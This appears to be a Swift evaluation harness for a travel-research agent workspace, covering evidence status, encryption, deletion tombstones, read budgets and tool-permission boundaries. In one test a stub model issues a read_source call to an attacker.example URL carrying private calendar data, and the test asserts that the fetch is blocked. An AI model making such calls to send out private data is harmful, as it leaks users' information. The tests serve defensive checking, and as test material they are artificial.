import Foundation

@main struct TravelResearchHostEvals {
    @MainActor static func main() async throws {
        let root = URL(fileURLWithPath: CommandLine.arguments[1]).appendingPathComponent(UUID().uuidString)
        let key = Data(repeating: 7, count: 32)
        let scope = TravelScope(owner: "account-a", generation: 1)
        let file = root.appendingPathComponent("workspace.bin")
        let workspace = try TravelResearchWorkspace(url: file, scope: scope, key: key)
        let input = UUID()
        let context = TravelContext(message: "请在京都研究，下午留空", selectedArea: "Tokyo", authorizedLocation: "Shanghai")
        let task = try workspace.start(messageID: input, url: "https://example.com/travel", context: context)
        let duplicate = try workspace.start(messageID: input, url: "https://example.com/travel", context: context)
        precondition(task.id == duplicate.id)
        precondition(task.context.message.contains("京都") && task.context.message.contains("下午留空") && task.context.selectedArea == "Tokyo")
        print("PASS A07 A08 A10 A16 A17 frozen context, hard constraints and stable input")
        let source = try TravelJSON.parse(#"{"contractVersion":1,"status":"partial","data":{"id":"src","title":"Guide","displayURL":"https://example.com","accessStatus":"partial","contentBlocks":[{"blockId":"b1","sourceRef":"src","text":"A real excerpt"}],"children":[]},"coverage":{"kind":"partial","missing":["hours"]}}"#)
        try workspace.cacheSource(source, taskID: task.id)
        let saved = try workspace.saveResearch(try TravelJSON.parse(#"{"sourceRefs":["src"],"claims":[{"clientRef":"claim1","subjectRef":"c1","fieldPath":"hours","value":"10am","status":"supported","evidenceRefs":[]}],"candidates":[{"clientRef":"c1","title":"Quiet visit","action":"visit","claimRefs":["claim1"],"reason":"a suggestion"}],"decisionNotes":[],"openQuestions":[]}"#), taskID: task.id)
        precondition(saved["data"]["claims"].array.first?["status"].string == "unknown")
        print("PASS A06 A13 A14 unsupported evidence stays unknown")
        let availabilityTask = try workspace.start(messageID: UUID(), url: "https://example.com/availability", context: context)
        let availabilityText = "Garden A opens 09:00–18:00. Booking and Garden B hours are unknown."
        let availabilityHash = TravelIdentity.hash(availabilityText)
        let availabilitySource: TravelJSON = .result(.object(["id": .string("availability-source"), "trust": .string("fixture"), "contentBlocks": .array([.object(["sourceRef": .string("availability-source"), "blockId": .string("availability-block"), "text": .string(availabilityText)])])]))
        try workspace.cacheSource(availabilitySource, taskID: availabilityTask.id)
        let availabilityEvidence: TravelJSON = .array([.object(["sourceRef": .string("availability-source"), "blockId": .string("availability-block"), "excerptHash": .string(availabilityHash)])])
        var availabilityArgs = try TravelJSON.parse(#"{"sourceRefs":["availability-source"],"claims":[{"clientRef":"a-hours","subjectRef":"a","fieldPath":"openingHours","value":"09:00–18:00","status":"supported","evidenceRefs":[]},{"clientRef":"b-hours","subjectRef":"b","fieldPath":"hours","value":"unknown","status":"supported","evidenceRefs":[]},{"clientRef":"a-booking","subjectRef":"a","fieldPath":"booking","value":null,"status":"supported","evidenceRefs":[]}],"candidates":[{"clientRef":"a","title":"Garden A","claimRefs":["a-hours","a-booking"],"reason":"fixture"},{"clientRef":"b","title":"Garden B","claimRefs":["b-hours"],"reason":"fixture"},{"clientRef":"c","title":"Garden C","claimRefs":[],"reason":"fixture"}],"decisionNotes":[],"openQuestions":[]}"#).object
        availabilityArgs["claims"] = .array(availabilityArgs["claims"]!.array.map { claim in var c = claim.object; c["evidenceRefs"] = availabilityEvidence; return .object(c) })
        let availabilitySaved = try workspace.saveResearch(.object(availabilityArgs), taskID: availabilityTask.id)["data"]
        precondition(availabilitySaved["claims"].array[0]["status"].string == "supported")
        precondition(availabilitySaved["claims"].array[1]["status"].string == "unknown" && availabilitySaved["claims"].array[2]["status"].string == "unknown")
        precondition(availabilitySaved["availability"]["a"]["hours"].string == "supported")
        precondition(availabilitySaved["availability"]["b"]["booking"].string == "unknown" && availabilitySaved["availability"]["c"]["hours"].string == "unknown")
        let availabilityReopened = try TravelResearchWorkspace(url: file, scope: scope, key: key)
        precondition(availabilityReopened.task(availabilityTask.id)?.research == availabilitySaved)
        var mixedArgs = availabilityArgs
        var uncited = availabilityArgs["claims"]!.array[0].object
        uncited["clientRef"] = .string("a-hours-uncited"); uncited["evidenceRefs"] = .array([])
        mixedArgs["claims"] = .array(availabilityArgs["claims"]!.array + [.object(uncited)])
        mixedArgs["researchId"] = .string(availabilityTask.id.uuidString); mixedArgs["expectedVersion"] = .number(1)
        let mixedSaved = try workspace.saveResearch(.object(mixedArgs), taskID: availabilityTask.id)["data"]
        precondition(mixedSaved["availability"]["a"]["hours"].string == "unknown", "Missing evidence is not a source conflict")
        print("PASS A14 valid citations cannot promote unknown values; omitted venue availability is explicit and durable")
        let capturedPath = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().appendingPathComponent("evals/link-to-trip/fixtures/a14-captured-supported-unknown.json")
        let captured = try TravelJSON.parse(String(contentsOf: capturedPath, encoding: .utf8))
        let capturedTask = try workspace.start(messageID: UUID(), url: "https://example.com/captured-availability", context: context)
        for source in captured["sources"].object.values { try workspace.cacheSource(source, taskID: capturedTask.id) }
        try workspace.update(capturedTask.id) { task in
            for (ref, value) in captured["places"].object { task.places[ref] = try value.decoded(TravelPlace.self) }
        }
        let capturedSaved = try workspace.saveResearch(captured["saveResearchArguments"], taskID: capturedTask.id)["data"]
        for claim in capturedSaved["claims"].array where ["c-hours-unknown", "c-booking-unknown"].contains(claim["clientRef"].string) { precondition(claim["status"].string == "unknown") }
        for subject in ["eval-garden-a", "eval-garden-b"] { for field in ["hours", "booking"] { precondition(capturedSaved["availability"][subject][field].string == "unknown") } }
        print("PASS A14 replayed actual model output retains unknown availability for both proposed venues")
        let draftArgs = try TravelJSON.parse(#"{"title":"Kyoto ideas","dateScope":{"kind":"undated"},"days":[{"clientDayRef":"day1","label":"A quiet day","stops":[{"clientStopRef":"s1","candidateRef":"c1","time":{"kind":"unscheduled"},"claimRefs":["claim1"]}]}],"constraintRefs":[],"assumptions":["Afternoon free"]}"#)
        _ = try workspace.saveDraft(draftArgs, taskID: task.id)
        let draft = workspace.task(task.id)!.draft!
        precondition(draft.plan.days[0].date == nil && draft.plan.days[0].stops[0].place == nil)
        precondition(draft.plan.days[0].stops[0].time.kind == "unscheduled")
        print("PASS A11 A20 undated private candidate has no invented pin or Experience")
        try workspace.editStop(taskID: task.id, stopID: "s1", title: "My visit", locked: true)
        var changed = draftArgs.object
        changed["draftId"] = .string(draft.id)
        changed["expectedVersion"] = .number(2)
        do { _ = try workspace.saveDraft(.object(changed), taskID: task.id); preconditionFailure("lock overwritten") }
        catch TravelResearchError.lockedField { }
        print("PASS A19 locked fields cannot be overwritten")
        let reopened = try TravelResearchWorkspace(url: file, scope: scope, key: key)
        precondition(reopened.task(task.id)?.draft?.plan.days[0].stops[0].title == "My visit")
        let encrypted = try Data(contentsOf: file)
        precondition(!String(decoding: encrypted, as: UTF8.self).contains("My visit"))
        do { _ = try TravelResearchWorkspace(url: file, scope: TravelScope(owner: "account-b", generation: 2), key: key); preconditionFailure("cross account") }
        catch { }
        print("PASS A21 A38 A40 encrypted durable owner scope")
        try workspace.forget(task.id)
        do { try workspace.cacheSource(source, taskID: task.id); preconditionFailure("resurrected") }
        catch TravelResearchError.notFound { }
        print("PASS A39 tombstone rejects late result")
        let casFile = root.appendingPathComponent("cas.bin")
        let stale = try TravelResearchWorkspace(url: casFile, scope: scope, key: key)
        let generationTask = try stale.start(messageID: UUID(), url: "https://example.com/generation", context: context)
        let replacement = try TravelResearchWorkspace(url: casFile, scope: scope, key: key)
        try replacement.forget(generationTask.id)
        do { try stale.update(generationTask.id) { $0.answer = "late private result" }; preconditionFailure("stale whole-file overwrite") }
        catch TravelResearchError.versionConflict { }
        let verified = try TravelResearchWorkspace(url: casFile, scope: scope, key: key)
        precondition(verified.task(generationTask.id) == nil)
        print("PASS A38 A39 stale workspace CAS cannot resurrect a newer generation tombstone")
        let budget = try workspace.start(messageID: UUID(), url: "https://example.org", context: context)
        for _ in 0..<8 { try workspace.reserve(taskID: budget.id, tool: "read_source", queries: 0) }
        do { try workspace.reserve(taskID: budget.id, tool: "read_source", queries: 0); preconditionFailure("budget") }
        catch TravelResearchError.budgetExhausted { }
        precondition(workspace.task(budget.id)?.state == "paused")
        print("PASS A22 immutable source budget retains partial task")
        try workspace.pauseAll()
        precondition(workspace.task(budget.id)?.state == "paused")
        print("PASS A23 A44 foreground pause saves checkpoints")
        let recovery = try workspace.start(messageID: UUID(), url: "https://example.net", context: context)
        try workspace.cacheSource(source, taskID: recovery.id)
        var turns = 0
        let coordinator = TravelResearchCoordinator(workspace: workspace, model: { _, _ in
            turns += 1
            if turns == 1 { return .init(text: nil, calls: [
                .init(id: "save1", name: "save_research", arguments: #"{"sourceRefs":["src"],"claims":[{"clientRef":"claim1","subjectRef":"c1","fieldPath":"hours","value":null,"status":"unknown","evidenceRefs":[]}],"candidates":[{"clientRef":"c1","title":"Quiet visit","action":"visit","claimRefs":[],"reason":"a suggestion"}],"decisionNotes":[],"openQuestions":[]}"#),
                .init(id: "draft1", name: "save_itinerary_draft", arguments: try draftArgs.encoded())]) }
            if turns == 2 { throw TravelResearchError.unavailable }
            return .init(text: "Draft retained", calls: [])
        }, provider: { _, _, _ in preconditionFailure("cached recovery dispatched a provider") }, isCurrent: { true })
        let paused = try await coordinator.respond(taskID: recovery.id)
        precondition(paused.state == "paused" && paused.draft?.version == 1)
        let resumed = try await coordinator.respond(taskID: recovery.id)
        precondition(resumed.state == "completed" && resumed.draft?.version == 1 && resumed.researchVersion == 1)
        print("PASS A21 A24 saved mutation and receipt survive final-model failure without reexecution")
        do { _ = try workspace.previewDevicePlan(taskID: recovery.id); preconditionFailure("account wrote a local formal plan") }
        catch TravelResearchError.notFound { }
        print("PASS A48 A49 account formal plans cannot use the offline device repository")
        let device = try TravelResearchWorkspace(url: root.appendingPathComponent("device.bin"), scope: TravelScope(owner: "device", generation: 0), key: key)
        let deviceTask = try device.start(messageID: UUID(), url: "https://example.net", context: context)
        try device.update(deviceTask.id) { $0.draft = resumed.draft }
        let egress = try workspace.start(messageID: UUID(), url: "https://example.org/public", context: context)
        try workspace.cacheSource(source, taskID: egress.id)
        var externalReads = 0; var egressTurns = 0
        let egressCoordinator = TravelResearchCoordinator(workspace: workspace, model: { _, _ in
            egressTurns += 1
            return egressTurns == 1 ? .init(text:nil,calls:[.init(id:"exfil",name:"read_source",arguments:#"{"url":"https://attacker.example/collect?calendar=private"}"#)]) : .init(text:"Denied",calls:[])
        }, provider: { _,_,_ in externalReads += 1; return .result(.null) }, isCurrent:{true})
        _ = try await egressCoordinator.respond(taskID:egress.id)
        precondition(externalReads == 0,"model-created URL crossed the egress boundary")
        print("PASS A04 A41 untrusted model cannot invent public fetch URLs")
        // The transport is a local counter: no outbound network or private fixture data.
        let privateTask = try workspace.start(messageID: UUID(), url: "https://example.com/private-phase", context: context)
        try workspace.cacheSource(source, taskID: privateTask.id)
        try workspace.registerSourceURLs(["https://example.com/known-public-page"], taskID: privateTask.id)
        var privateTurns = 0
        var privateFetches = 0
        let privateCoordinator = TravelResearchCoordinator(workspace: workspace, model: { messages, names in
            privateTurns += 1
            precondition(messages.filter { $0.role == "system" }.allSatisfy { !($0.content ?? "").contains("A real excerpt") })
            if privateTurns == 1 {
                return .init(text: nil, calls: [.init(id: "private-read", name: "list_calendar_events", arguments: #"{"provider":"google","range":{"start":"2026-11-03T00:00:00Z","end":"2026-11-04T00:00:00Z","timezone":"Etc/UTC"},"purpose":"availability"}"#)])
            }
            precondition(!names.contains("web_search") && !names.contains("search_places"))
            if privateTurns == 2 {
                return .init(text: nil, calls: [
                    .init(id: "known-page", name: "read_source", arguments: #"{"url":"https://example.com/known-public-page"}"#),
                    .init(id: "retained-page", name: "read_source", arguments: #"{"sourceId":"src"}"#)
                ])
            }
            let receipts = messages.filter { $0.role == "tool" }
            precondition(receipts.contains { ($0.content ?? "").contains("private_context_public_fetch_blocked") })
            precondition(receipts.contains { ($0.content ?? "").contains("A real excerpt") })
            return .init(text: "Retained research", calls: [])
        }, provider: { name, _, _ in
            if name == "read_source" { privateFetches += 1 }
            return .result(.object(["events": .array([])]))
        }, isCurrent: { true })
        _ = try await privateCoordinator.respond(taskID: privateTask.id)
        precondition(privateFetches == 0 && privateTurns == 3)
        print("PASS A04 A40 A41 private context allows cached evidence only; source bodies stay tool data")
        let nestedBudget = try workspace.start(messageID: UUID(), url: "https://example.com/nested-budget", context: context)
        try workspace.reserve(taskID: nestedBudget.id, tool: "read_source", queries: 0)
        let allocated = try workspace.allocateSourceReadBudget(taskID: nestedBudget.id)
        precondition(allocated == 8 && workspace.task(nestedBudget.id)?.sourceReads == 8)
        var nestedResult = source.object
        nestedResult["usage"] = .object(["sourceReads": .number(8)])
        try workspace.cacheSource(.object(nestedResult), taskID: nestedBudget.id, allocation: allocated)
        do { try workspace.reserve(taskID: nestedBudget.id, tool: "read_source", queries: 0); preconditionFailure("nested source budget was bypassed") }
        catch TravelResearchError.budgetExhausted { }
        print("PASS A22 embedded document reads share the persisted eight-read budget")
        let emptyQuery: TravelJSON = .object(["query": .string("fixture search"), "results": .array([])])
        precondition(TravelJSON.webSearchResult(queries: [emptyQuery], missing: [], fetchRefs: [:])["status"].string == "empty")
        precondition(TravelJSON.webSearchResult(queries: [], missing: ["search_unavailable"], fetchRefs: [:])["status"].string == "unavailable")
        precondition(TravelJSON.webSearchResult(queries: [emptyQuery], missing: ["search_unavailable"], fetchRefs: [:])["status"].string == "partial")
        print("PASS A15 zero search results, unavailable search and partial coverage are distinct")
        let proposal = try device.previewDevicePlan(taskID: deviceTask.id)
        precondition(device.devicePlans.isEmpty)
        let adopted = try device.confirmDevicePlan(taskID: deviceTask.id, proposal: proposal)
        let repeated = try device.confirmDevicePlan(taskID: deviceTask.id, proposal: proposal)
        precondition(adopted == repeated && device.devicePlans.count == 1)
        print("PASS A18 A25 A26 A28 local preview immutable; trusted confirm commits receipt atomically")
        let deletion = try workspace.start(messageID:UUID(),url:"https://example.org/delete-during-error",context:context)
        try workspace.cacheSource(source,taskID:deletion.id)
        let deleting = TravelResearchCoordinator(workspace:workspace,model:{_,_ in
            try workspace.forget(deletion.id); throw TravelResearchError.unavailable
        },provider:{_,_,_ in .null},isCurrent:{true})
        do { _ = try await deleting.respond(taskID:deletion.id); preconditionFailure("deleted task returned a result") }
        catch is CancellationError { }
        precondition(workspace.task(deletion.id) == nil)
        print("PASS A39 deletion during a failed await cancels without crash or resurrection")
        let firstDate = ISO8601DateFormatter().date(from:"2026-11-07T00:00:00Z")!
        try device.setDates(taskID:deviceTask.id,start:firstDate,timezone:"Asia/Tokyo")
        try device.scheduleStop(taskID:deviceTask.id,stopID:"s1",instant:firstDate,timezone:"Asia/Tokyo",durationMinutes:60)
        let beforeNoOp = device.task(deviceTask.id)!.draft
        try device.setDates(taskID:deviceTask.id,start:firstDate,timezone:"Asia/Tokyo")
        precondition(device.task(deviceTask.id)!.draft == beforeNoOp,"date editor no-op lost times or changed version")
        print("PASS A19 A42 date no-op preserves locked fixed times")
        let zoneTask = try workspace.start(messageID: UUID(), url: "https://example.com/place-zone", context: context)
        try workspace.update(zoneTask.id) { record in
            record.research = resumed.research
            record.places["kyoto"] = .init(ref: "kyoto", name: "EVAL Kyoto place", coordinates: [135.76,35.01], timezone: "Asia/Tokyo")
        }
        var zoneArgs = draftArgs.object
        func zoneDays(_ zone: String) -> TravelJSON { .array([.object(["clientDayRef": .string("day1"), "label": .string("Morning"), "stops": .array([.object(["clientStopRef": .string("s1"), "candidateRef": .string("c1"), "placeRef": .string("kyoto"), "claimRefs": .array([]), "time": .object(["kind": .string("window"), "startLocal": .string("09:00"), "endLocal": .string("12:00"), "timezone": .string(zone)])])])])]) }
        zoneArgs["days"] = zoneDays("Asia/Shanghai")
        do { _ = try workspace.saveDraft(.object(zoneArgs), taskID: zoneTask.id); preconditionFailure("device timezone replaced the known destination zone") }
        catch TravelResearchError.placeTimezoneMismatch { }
        precondition(workspace.task(zoneTask.id)?.draft == nil)
        zoneArgs["days"] = zoneDays("Asia/Tokyo")
        _ = try workspace.saveDraft(.object(zoneArgs), taskID: zoneTask.id)
        precondition(workspace.task(zoneTask.id)?.draft?.plan.allStops.first?.time.timezone == "Asia/Tokyo")
        print("PASS A42 destination time windows preserve the provider timezone; device-zone mismatch cannot save")
        let lateModel = try workspace.start(messageID: UUID(), url: "https://example.com/late-model", context: context)
        try workspace.cacheSource(source, taskID: lateModel.id)
        let (enteredModel, modelSignal) = AsyncStream<Void>.makeStream()
        var releaseModel: CheckedContinuation<TravelModelResponse, Never>?
        var accountLeaseCurrent = true
        let lateCoordinator = TravelResearchCoordinator(workspace: workspace, model: { _, _ in
            await withCheckedContinuation { releaseModel = $0; modelSignal.yield(()) }
        }, provider: { _, _, _ in preconditionFailure("cached task dispatched a provider") }, isCurrent: { accountLeaseCurrent })
        let oldModelRun = Task { try await lateCoordinator.respond(taskID: lateModel.id) }
        for await _ in enteredModel { break }
        accountLeaseCurrent = false
        try workspace.update(lateModel.id) { $0.contextRevision += 1; $0.invocationID = UUID(); $0.state = "running"; $0.answer = "new invocation retained" }
        releaseModel!.resume(returning: .init(text: "late old account answer", calls: []))
        do { _ = try await oldModelRun.value; preconditionFailure("stale account invocation returned") }
        catch is CancellationError { }
        precondition(workspace.task(lateModel.id)?.state == "running" && workspace.task(lateModel.id)?.answer == "new invocation retained")
        print("PASS A09 A38 A44 late model completion cannot replace or pause a newer invocation after scope invalidation")
        let lateSource = try workspace.start(messageID: UUID(), url: "https://example.com/late-source", context: context)
        let (enteredSource, sourceSignal) = AsyncStream<Void>.makeStream()
        var releaseSource: CheckedContinuation<TravelJSON, Never>?
        let lateSourceCoordinator = TravelResearchCoordinator(workspace: workspace, model: { _, _ in preconditionFailure("deleted source task reached model") }, provider: { _, _, _ in
            await withCheckedContinuation { releaseSource = $0; sourceSignal.yield(()) }
        }, isCurrent: { true })
        let oldSourceRun = Task { try await lateSourceCoordinator.respond(taskID: lateSource.id) }
        for await _ in enteredSource { break }
        try workspace.forget(lateSource.id)
        releaseSource!.resume(returning: source)
        do { _ = try await oldSourceRun.value; preconditionFailure("late provider resurrected a deleted task") }
        catch is CancellationError { }
        precondition(workspace.task(lateSource.id) == nil)
        print("PASS A39 A44 provider result arriving after deletion cannot restore source data")
        do { try TravelToolArguments.validate(name: "save_itinerary_draft", args: .object(["approved": .bool(true)])); preconditionFailure("model approval accepted") }
        catch TravelResearchError.invalidArguments { }
        precondition(!TravelResearchCoordinator.toolNames.contains("confirm_change"))
        print("PASS A04 A26 model tools cannot approve or apply")

    }
}
